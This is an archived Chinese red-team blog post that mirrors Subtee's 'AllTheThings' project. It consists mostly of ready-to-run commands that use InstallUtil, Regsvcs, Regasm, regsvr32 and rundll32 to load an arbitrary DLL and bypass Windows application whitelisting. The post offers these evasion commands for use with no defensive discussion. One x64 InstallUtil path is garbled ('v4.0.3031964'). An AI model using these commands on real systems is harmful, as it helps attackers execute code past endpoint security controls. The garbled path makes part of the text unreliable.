---
title: Subtee_AllTheThings
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/Subtee-AllTheThings.html
published_at: '2018-01-14'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: Subtee的项目我已经上传了我的GitHub了。https://github.com/demonsec666/Subtee_AllTheThings Includes 5 Known Application Whitelisting
  Bypass Techniques in One File. 1. InstallU...
license: 版权归原作者所有
content_hash: sha256:19677d5e19be3dadc1b3777c28c2d2917e4c15c97c88aaeb6b1103ca82fc3242
---

> **原文标题**：Subtee_AllTheThings
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/Subtee-AllTheThings.html>
> **发布日期**：2018-01-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/3F0D6AE9EBB9862FD2C7093C72B71FB0.png)

Subtee的项目我已经上传了我的GitHub了。
<https://github.com/demonsec666/Subtee_AllTheThings>

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/EAD95DD2-983D-414E-9001-A437C9FF6E4A.png)

Includes 5 Known Application Whitelisting Bypass Techniques in One File.

### 1. InstallUtil.exe

### 2. Regsvcs.exe

### 3. Regasm.exe

## 4. regsvr32.exe

### 5. rundll32.exe

## Usage:

## 1.

x86 - C:\Windows\Microsoft.NET\Framework\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U AllTheThings.dll

x64 - C:\Windows\Microsoft.NET\Framework64\v4.0.3031964\InstallUtil.exe /logfile= /LogToConsole=false /U AllTheThings.dll

## 2.

x86 C:\Windows\Microsoft.NET\Framework\v4.0.30319\regsvcs.exe AllTheThings.dll

x64 C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regsvcs.exe AllTheThings.dll

## 3.

x86 C:\Windows\Microsoft.NET\Framework\v4.0.30319\regasm.exe /U AllTheThings.dll

x64 C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /U AllTheThings.dll

## 4.

regsvr32 /s /u AllTheThings.dll –>Calls DllUnregisterServer

regsvr32 /s AllTheThings.dll –> Calls DllRegisterServer

## 5.

rundll32 AllTheThings.dll,EntryPoint

---
